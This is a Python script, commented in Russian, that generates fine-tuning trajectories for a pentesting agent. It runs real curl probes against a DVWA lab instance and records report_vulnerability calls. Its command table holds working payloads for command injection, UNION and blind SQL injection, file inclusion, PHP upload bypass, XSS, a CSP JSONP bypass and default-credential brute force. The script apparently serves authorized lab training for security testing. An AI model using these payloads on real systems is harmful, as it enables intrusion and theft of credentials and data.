#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""build_traj_report.py — этапы 6-8: траектории с обязательным report_vulnerability.

Источник данных — живой стенд DVWA high. Каждая траектория:

    system  — роль оператора и правила улик
    user    — миссия по модулю
    prep    — 4 пары bash/tool: логин и переключение уровня (реальные токены)
    probe   — одна bash-команда на модуль (корректное экранирование)
    tool    — вывод обёртки: [EVID req_... 200 METHOD] + [IMPACT ...] + тело
    report  — report_vulnerability с РЕАЛЬНЫМ req_ id из вывода
              (обязателен, если признак воздействия наблюдался)
    либо    — текст «закрыто» без регистрации, если защита сработала

Дополнительно repair.jsonl: сломанная команда -> SHIM_GUARD -> исправленная
команда -> тот же реальный запрос -> регистрация.

Валидация: validate_traj_report.py проверяет bash -n, наличие req_ id
в выводе перед отчётом, endpoint модуля, отсутствие дублей.
"""
import json
import os
import re
import subprocess
import sys
import time

B = "http://194.247.183.45:8081"
OUT = "/root/datasets/exploits_traj3"
SID = "ses_trajbuild"
REPS = 3
SCOPE = "/tmp/cs_evid_scope"
SESS = "/tmp/cs_evid_session"
JAR = "/tmp/c.txt"
ENV = dict(os.environ, PATH="/usr/local/bin:" + os.environ.get("PATH", ""))

SYSTEM = (
    "Ты — пентестер-оператор. Работай только в разрешённом scope. Каждое действие "
    "выполняй вызовом инструмента bash: один вызов — одна команда. Текст пиши только "
    "для вывода. Любую находку подтверждай реальным HTTP-запросом и наблюдаемым "
    "признаком в ответе. Строка [EVID req_...] в выводе — это id улики; регистрируй "
    "находку вызовом report_vulnerability РОВНО ОДИН РАЗ и обязательно указывай этот "
    "req_ id в evidence_request_ids. Не выдумывай endpoint, улики и вывод инструментов. "
    "Если защита работает — фиксируй «закрыто» и не регистрируй находку."
)

# Модуль -> (endpoint, severity, cwe, cvss, title, описание, рекомендация)
MODULES = {
    "brute": ("/vulnerabilities/brute/", "medium", "CWE-307", 5.3,
              "Подбор пароля без блокировки и задержки (DVWA brute)",
              "Модуль Brute Force принимает неограниченное число попыток без задержки, "
              "блокировки и CAPTCHA. Верные учётные данные admin/password принимаются "
              "многократно, признаки throttling отсутствуют.",
              "Ввести задержку и блокировку после N неудачных попыток, добавить CAPTCHA "
              "и журналирование неуспешных входов."),
    "exec": ("/vulnerabilities/exec/", "high", "CWE-78", 9.8,
             "Внедрение команд ОС в модуле exec",
             "Параметр ip передаётся в shell через конвейер: символ | не фильтруется, "
             "команда id выполняется от имени веб-сервера.",
             "Не передавать ввод в shell: использовать escapeshellarg и список аргументов."),
    "csrf": ("/vulnerabilities/csrf/", "medium", "CWE-352", 6.5,
             "CSRF: смена пароля без токена",
             "Смена пароля выполняется GET-запросом без CSRF-токена и проверки "
             "исходного пароля.",
             "Требовать CSRF-токен и подтверждение текущего пароля, перейти на POST."),
    "fi": ("/vulnerabilities/fi/", "high", "CWE-98", 8.8,
           "Локальное включение файла (LFI) в модуле fi",
           "Параметр page попадает в include() без нормализации: схема file:// "
           "позволяет включить локальный файл и прочитать его содержимое.",
           "Использовать белый список страниц и не передавать пользовательский ввод в include()."),
    "upload": ("/vulnerabilities/upload/", "high", "CWE-434", 9.8,
               "Загрузка исполняемого PHP-файла (DVWA upload)",
               "Проверка расширения обходится двойным расширением .php.jpg и GIF-заголовком; "
               "файл сохраняется в доступный каталог и исполняется.",
               "Проверять содержимое файла, переименовывать на сервере и запрещать "
               "исполнение в каталоге загрузок."),
    "sqli": ("/vulnerabilities/sqli/", "high", "CWE-89", 9.8,
             "SQL-инъекция через сохранённый в сессии id (DVWA sqli, high)",
             "Значение id сохраняется в сессии через session-input.php и затем "
             "подставляется в запрос без параметризации; UNION SELECT возвращает "
             "логины и хеши паролей.",
             "Использовать подготовленные выражения и валидировать тип идентификатора."),
    "sqli_blind": ("/vulnerabilities/sqli_blind/", "high", "CWE-89", 8.8,
                   "Слепая SQL-инъекция через cookie id (DVWA sqli_blind, high)",
                   "Cookie id подставляется в запрос без параметризации: логические "
                   "условия меняют ответ (exists / отсутствует), что позволяет извлекать данные.",
                   "Параметризовать запросы и не доверять cookie как источнику идентификатора."),
    "xss_r": ("/vulnerabilities/xss_r/", "medium", "CWE-79", 6.1,
              "Отражённый XSS в параметре name (DVWA xss_r)",
              "Параметр name возвращается в HTML без экранирования: тег <svg onload> "
              "исполняется в браузере жертвы.",
              "Экранировать вывод контекстно (htmlspecialchars) и включить CSP."),
    "xss_s": ("/vulnerabilities/xss_s/", "medium", "CWE-79", 6.1,
              "Хранимый XSS в гостевой книге (DVWA xss_s)",
              "Сообщение гостевой книги сохраняется и выводится без экранирования: "
              "<svg onload> исполняется у каждого посетителя страницы.",
              "Экранировать вывод и валидировать вход, включить CSP."),
    "xss_d": ("/vulnerabilities/xss_d/", "medium", "CWE-79", 6.1,
              "DOM XSS через параметр default (DVWA xss_d)",
              "Параметр default подставляется в DOM без проверки: при отсутствии "
              "белого списка скрипт исполняется.",
              "Использовать белый список значений и не вставлять ввод в DOM как HTML."),
    "csp": ("/vulnerabilities/csp/source/jsonp.php", "medium", "CWE-79", 6.1,
            "Обход CSP 'self' через JSONP-эндпоинт (DVWA csp, high)",
            "Заголовок CSP разрешает script-src 'self', но собственный JSONP-эндпоинт "
            "возвращает вызываемый callback, что позволяет исполнить код в контексте сайта.",
            "Убрать JSONP, валидировать callback по белому списку, ужесточить CSP."),
    "javascript": ("/vulnerabilities/javascript/", "low", "CWE-602", 3.7,
                   "Вычислимый токен вместо секретной фразы (DVWA javascript)",
                   "Проверка выполняется на клиенте: токен вычисляется из публичной "
                   "формулы sha256, поэтому защита обходится вычислением значения.",
                   "Перенести проверку на сервер и использовать серверный секрет."),
    "weak_id": ("/vulnerabilities/weak_id/", "low", "CWE-330", 3.7,
                "Предсказуемый идентификатор сессии md5(счётчик) (DVWA weak_id)",
                "Идентификатор выдаётся как md5 от последовательного целого, что делает "
                "его предсказуемым и позволяет подобрать чужую сессию.",
                "Генерировать идентификаторы криптостойким ГПСЧ достаточной длины."),
}

# Канонические команды high: те же, что в гейте покрытия шима.
CMDS = {
    "brute": ("T=$(curl -s -b /tmp/c.txt 'B/vulnerabilities/brute/' | "
              "sed -n \"s/.*name='user_token' value='\\([^']*\\)'.*/\\1/p\" | head -1); "
              "curl -s -b /tmp/c.txt \"B/vulnerabilities/brute/?username=admin"
              "&password=password&Login=Login&user_token=$T\""),
    "exec": ("curl -s -b /tmp/c.txt --data-urlencode 'ip=127.0.0.1|id' "
             "--data 'Submit=Submit' 'B/vulnerabilities/exec/'"),
    "csrf": "curl -s -b /tmp/c.txt 'B/vulnerabilities/csrf/'",
    "fi": ("curl -s -b /tmp/c.txt "
           "'B/vulnerabilities/fi/?page=file:///var/www/html/hackable/flags/fi.php'"),
    "upload": ("printf 'GIF89a<?php echo 7; ?>' > /tmp/p.php.jpg; "
               "curl -s -b /tmp/c.txt -F 'uploaded=@/tmp/p.php.jpg;type=image/jpeg' "
               "-F 'Upload=Upload' 'B/vulnerabilities/upload/'"),
    "sqli": ("curl -s -b /tmp/c.txt --data-urlencode \"id=1' UNION SELECT "
             "user,password FROM users-- -\" "
             "'B/vulnerabilities/sqli/session-input.php' >/dev/null; "
             "curl -s -b /tmp/c.txt 'B/vulnerabilities/sqli/'"),
    "sqli_blind": ("SID=$(awk '$6==\"PHPSESSID\"{print $7}' /tmp/c.txt | tail -1); "
                   "curl -s -b \"PHPSESSID=$SID; security=high; id=1' AND '1'='1\" "
                   "'B/vulnerabilities/sqli_blind/'; printf '\\n----\\n'; "
                   "curl -s -b \"PHPSESSID=$SID; security=high; id=1' AND '1'='2\" "
                   "'B/vulnerabilities/sqli_blind/'"),
    "xss_r": ("curl -s -b /tmp/c.txt "
              "'B/vulnerabilities/xss_r/?name=%3Csvg%20onload%3Dalert(1)%3E'"),
    "xss_s": ("curl -s -b /tmp/c.txt --data 'txtName=%3Csvg%20onload%3Dalert(1)%3E"
              "&mtxMessage=hi&btnSign=Sign+Guestbook' 'B/vulnerabilities/xss_s/' "
              ">/dev/null; curl -s -b /tmp/c.txt 'B/vulnerabilities/xss_s/'"),
    "xss_d": ("curl -s -i -b /tmp/c.txt "
              "'B/vulnerabilities/xss_d/?default=%3Cscript%3Ealert(1)%3C/script%3E'"),
    "csp": ("curl -s -b /tmp/c.txt "
            "'B/vulnerabilities/csp/source/jsonp.php?callback=alert(1)'"),
    "javascript": ("curl -s -b /tmp/c.txt --data 'phrase=success&token="
                   "ec7ef8687050b6fe803867ea696734c67b541dfafb286a0b1239f42ac5b0aa84"
                   "&send=Submit' 'B/vulnerabilities/javascript/'"),
    "weak_id": ("curl -s -i -b /tmp/c.txt --data 'Generate=Generate' "
                "'B/vulnerabilities/weak_id/'"),
}

ORDER = ["brute", "exec", "csrf", "fi", "upload", "sqli", "sqli_blind",
         "xss_r", "xss_s", "xss_d", "csp", "javascript", "weak_id"]


def run(cmd):
    """Реальное исполнение команды через обёртку улик."""
    p = subprocess.run(["bash", "-c", cmd], capture_output=True, text=True,
                       env=ENV, timeout=60)
    out = (p.stdout or "") + (p.stderr or "")
    return out


def tc_bash(command, description=""):
    # Плоский формат tool_calls — тот, который разбирает render_and_mask
    # в train_qlora.py ({"name":..., "arguments":{...}}).
    return {"role": "assistant", "content": "",
            "tool_calls": [{"name": "bash",
                            "arguments": {"command": command,
                                          "description": description}}]}


def tool_out(text):
    return {"role": "tool", "content": text}


def evid_ids(text):
    return re.findall(r"\[EVID (req_[0-9a-f]{6,})", text or "")


def id_with_snippet(text, snippet):
    """id той улики, в чьём фрагменте виден признак (а не просто последняя)."""
    if not text:
        return ""
    parts = re.split(r"(?=\[EVID req_)", text)
    for part in parts:
        ids = evid_ids(part)
        if not ids:
            continue
        if not snippet or snippet.lower() in part.lower():
            return ids[0]
    ids = evid_ids(text)
    return ids[-1] if ids else ""


def trim(text, module=None, limit=1400):
    """Маркеры + признак воздействия: голова окна и фрагмент вокруг маркера."""
    t = text or ""
    if len(t) <= limit:
        return t
    head = t[:700]
    snip = marker_snippet(module, t) if module else ""
    if snip and snip.lower() not in head.lower():
        i = t.lower().find(snip.lower())
        if i >= 0:
            head += "\n…\n" + t[max(0, i - 220):i + 320]
    return head + "\n… (вывод обрезан)"


def prep(level):
    """Логин и переключение уровня реальными запросами; возвращает пары."""
    pairs = []
    out1 = run("curl -s -c /tmp/c.txt 'B/login.php' | "
               "grep -o \"user_token' value='[a-f0-9]*\"".replace("B/", B + "/"))
    m = re.search(r"value='([a-f0-9]+)", out1)
    if not m:
        return None
    tok = m.group(1)
    pairs.append((tc_bash("curl -s -c /tmp/c.txt '%s/login.php' | "
                          "grep -o \"user_token' value='[a-f0-9]*\"" % B, "токен входа"),
                  trim(out1, 200)))
    out2 = run("curl -s -c /tmp/c.txt -b /tmp/c.txt -d "
               "'username=admin&password=password&Login=Login&user_token=%s' "
               "-o /dev/null -w '%%{http_code} %%{redirect_url}' '%s/login.php'"
               % (tok, B))
    pairs.append((tc_bash("curl -s -c /tmp/c.txt -b /tmp/c.txt -d "
                          "'username=admin&password=password&Login=Login&user_token=%s' "
                          "-o /dev/null -w '%%{http_code} %%{redirect_url}' '%s/login.php'"
                          % (tok, B), "вход"), trim(out2, 200)))
    out3 = run("curl -s -c /tmp/c.txt -b /tmp/c.txt '%s/security.php' | "
               "grep -o \"user_token' value='[a-f0-9]*\"" % B)
    m3 = re.search(r"value='([a-f0-9]+)", out3)
    if not m3:
        return None
    tok3 = m3.group(1)
    pairs.append((tc_bash("curl -s -c /tmp/c.txt -b /tmp/c.txt '%s/security.php' | "
                          "grep -o \"user_token' value='[a-f0-9]*\"" % B, "токен уровня"),
                  trim(out3, 200)))
    out4 = run("curl -s -c /tmp/c.txt -b /tmp/c.txt -d "
               "'security=%s&seclev_submit=Submit&user_token=%s' "
               "-o /dev/null -w '%%{http_code}' '%s/security.php'" % (level, tok3, B))
    pairs.append((tc_bash("curl -s -c /tmp/c.txt -b /tmp/c.txt -d "
                          "'security=%s&seclev_submit=Submit&user_token=%s' "
                          "-o /dev/null -w '%%{http_code}' '%s/security.php'"
                          % (level, tok3, B), "уровень " + level), trim(out4, 200)))
    return pairs


def marker_snippet(module, text):
    """Фактический фрагмент ответа, доказывающий воздействие."""
    pats = {
        "exec": r"uid=\d+\([^)]+\)",
        "sqli": r"[a-f0-9]{32}",
        "sqli_blind": r"User ID exists in the database",
        "fi": r"Bond\. James Bond",
        "upload": r"succes+fully uploaded",
        "xss_r": r"<svg onload=alert\(1\)>",
        "xss_s": r"<svg onload=alert\(1\)>",
        "xss_d": r"<script>alert\(1\)</script>",
        "csp": r'alert\(1\)\(\{"answer":"15"\}\)',
        "javascript": r"Well done!",
        "weak_id": r"Set-Cookie: dvwaSession=[0-9a-f]{32}",
        "brute": r"Welcome to the password protected area",
    }
    pat = pats.get(module)
    if not pat:
        return ""
    m = re.search(pat, text or "", re.I | re.S)
    return m.group(0)[:200] if m else ""


def verdict(module, text):
    """('verified', snippet) если признак наблюдался, иначе ('closed', reason)."""
    snip = marker_snippet(module, text)
    if "[IMPACT impact=" in (text or ""):
        return "verified", snip
    if snip:
        return "verified", snip
    if module == "csrf":
        if "user_token" in (text or ""):
            return "closed", ("форма содержит user_token, запрос без токена "
                               "не меняет пароль")
        return "closed", "смена пароля не подтверждена"
    if module == "xss_d":
        if re.search(r"HTTP/[\d.]+ 302", text or ""):
            return "closed", "параметр default отклонён (302 на белый список)"
        return "closed", "payload не отражён"
    return "closed", "наблюдаемого признака нет"


def report_call(module, cmd, ids, snippet):
    ep, sev, cwe, cvss, title, desc, rec = MODULES[module]
    args = {
        "title": title,
        "description": desc + (" Наблюдаемый признак: %s." % snippet if snippet else ""),
        "endpoint": ep,
        "severity": sev,
        "cwe_id": cwe,
        "cvss_score": cvss,
        "recommendation": rec,
        "poc": cmd,
        "steps_to_reproduce": (
            "1. Открыть %s/login.php и войти admin/password (сессия в /tmp/c.txt).\n"
            "2. Переключить security на high через /security.php.\n"
            "3. Выполнить: %s\n"
            "4. Убедиться в наблюдаемом признаке: %s." % (B, cmd, snippet or "см. вывод")
        ),
        "evidence_request_ids": ids,
    }
    return {"role": "assistant", "content": "",
            "tool_calls": [{"name": "report_vulnerability",
                            "arguments": args}]}


def closed_text(module, reason):
    ep = MODULES[module][0]
    return ("Итог: модуль %s — «закрыто». Причина: %s. Наблюдаемого признака "
            "воздействия нет, поэтому находку не регистрирую (endpoint %s)."
            % (module, reason, ep))


def user_text(module):
    return ("Миссия: проверить модуль %s стенда DVWA (уровень high) и подтвердить "
            "уязвимость реальным запросом. Цель: %s. Учётные данные admin/password. "
            "Если защита работает — отметь «закрыто», находку не регистрируй."
            % (module, B))


def build_one(module, pairs, rep):
    cmd = CMDS[module].replace("B/", B + "/")
    out = run(cmd)
    msgs = [{"role": "system", "content": SYSTEM},
            {"role": "user", "content": user_text(module)}]
    for tc, to in pairs:
        msgs.append(tc)
        msgs.append(tool_out(to))
    msgs.append(tc_bash(cmd, "проверка " + module))
    msgs.append(tool_out(trim(out, module)))
    state, snippet = verdict(module, out)
    if state == "verified":
        rid = id_with_snippet(out, snippet)
        if not rid:
            return None, "no_evid_id"
        msgs.append(report_call(module, cmd, [rid], snippet))
    else:
        msgs.append({"role": "assistant", "content": closed_text(module, snippet)})
    return {"messages": msgs, "meta": {"module": module, "level": "high", "rep": rep,
                                       "state": state, "ids": evid_ids(out)}}, ""


REPAIRS = [
    # (сломанная команда, код гейта, модуль)
    ("curl -s -b /tmp/c.txt --data 'ip=127.0.0.1|id 'B/vulnerabilities/exec/'",
     "SYNTAX", "exec"),
    ("curl --cookie /tmp/c.txt --data-binary 'ip=127.0.0.1|id'",
     "CURL_NO_TARGET", "exec"),
    ("curl -s -b /tmp/c.txt "
     "'B/vulnerabilities/fi/?page=../../hackable/flags/fi.php'",
     "SYNTAX", "fi"),
    ("curl -s -b /tmp/c.txt 'B/vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -",
     "SYNTAX", "sqli"),
    ("curl -s -b /tmp/c.txt 'B/vulnerabilities/xss_r/?name=<svg onload=alert(1)>'",
     "SYNTAX", "xss_r"),
    ("curl -s -b /tmp/c.txt --data 'txtName=<svg onload=alert(1)>&mtxMessage=hi&btnSign=Sign Guestbook' 'B/vulnerabilities/xss_s/'",
     "SYNTAX", "xss_s"),
    ("curl -s -b /tmp/c.txt 'B/vulnerabilities/brute/?username=admin&password=password&Login=Login&user_token=",
     "SYNTAX", "brute"),
    ("curl -s -i -b /tmp/c.txt 'B/vulnerabilities/xss_d/?default=<script>alert(1)</script>'",
     "SYNTAX", "xss_d"),
    ("curl -s -b /tmp/c.txt --data 'Generate=Generate'",
     "CURL_NO_TARGET", "weak_id"),
    ("curl -s -i -b /tmp/c.txt --data 'Generate=Generate' 'B/vulnerabilities/weak_id" ,
     "SYNTAX", "weak_id"),
]


def build_repairs():
    recs = []
    for bad, code, module in REPAIRS:
        bad_cmd = bad.replace("B/", B + "/")
        good = CMDS[module].replace("B/", B + "/")
        out = run(good)
        state, snippet = verdict(module, out)
        if state != "verified":
            continue
        rid = id_with_snippet(out, snippet)
        if not rid:
            continue
        guard = "SHIM_GUARD=%s:%s" % (code, "bash" if code == "SYNTAX" else "curl")
        msgs = [{"role": "system", "content": SYSTEM},
                {"role": "user", "content": user_text(module)},
                tc_bash(bad_cmd, "черновая команда"),
                tool_out(guard + "\nexit status 1"),
                tc_bash(good, "исправленная команда"),
                tool_out(trim(out, module))]
        msgs.append(report_call(module, good, [rid], snippet))
        recs.append({"messages": msgs,
                     "meta": {"module": module, "level": "high", "rep": -1,
                              "state": "verified", "guard": code,
                              "ids": evid_ids(out)}})
    return recs


def main():
    os.makedirs(OUT, exist_ok=True)
    with open(SESS, "w") as f:
        f.write(SID)
    with open(SCOPE, "w") as f:
        f.write("194.247.183.45\n")
    reps = max(1, int(os.environ.get("TRAJ_REPS", REPS)))
    mods = [m for m in os.environ.get("TRAJ_MODULES", "").split(",") if m] or ORDER
    recs, fails = [], []
    for rep in range(reps):
        pairs = prep("high")
        if not pairs:
            print("prep failed at rep %d" % rep, file=sys.stderr)
            return 2
        print("rep %d: prep ok" % rep, file=sys.stderr)
        for module in mods:
            rec, err = build_one(module, pairs, rep)
            if rec is None:
                fails.append((module, rep, err))
                print("  %-11s FAIL %s" % (module, err), file=sys.stderr)
                continue
            recs.append(rec)
            print("  %-11s %s" % (module, rec["meta"]["state"]), file=sys.stderr)
            sys.stderr.flush()
    repair = build_repairs()
    print("repair: %d" % len(repair), file=sys.stderr)

    val = [r for r in recs if r["meta"]["rep"] == reps - 1]
    train = [r for r in recs if r["meta"]["rep"] != reps - 1] + repair
    allrecs = train + val
    with open(os.path.join(OUT, "train.jsonl"), "w", encoding="utf-8") as f:
        for r in train:
            f.write(json.dumps({"messages": r["messages"]}, ensure_ascii=False) + "\n")
    with open(os.path.join(OUT, "val.jsonl"), "w", encoding="utf-8") as f:
        for r in val:
            f.write(json.dumps({"messages": r["messages"]}, ensure_ascii=False) + "\n")
    with open(os.path.join(OUT, "meta.jsonl"), "w", encoding="utf-8") as f:
        for r in allrecs:
            f.write(json.dumps(r["meta"], ensure_ascii=False) + "\n")
    stats = {
        "total": len(allrecs), "train": len(train), "val": len(val),
        "main": len(recs), "repair": len(repair),
        "level": "high", "reps": reps, "modules": mods,
        "verified": sum(1 for r in allrecs if r["meta"]["state"] == "verified"),
        "closed": sum(1 for r in allrecs if r["meta"]["state"] == "closed"),
        "fails": fails,
        "format": "agent tool_calls bash + tool output with [EVID req_...] + report_vulnerability",
        "built_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(OUT, "stats.json"), "w", encoding="utf-8") as f:
        json.dump(stats, f, ensure_ascii=False, indent=2)
    print(json.dumps(stats, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
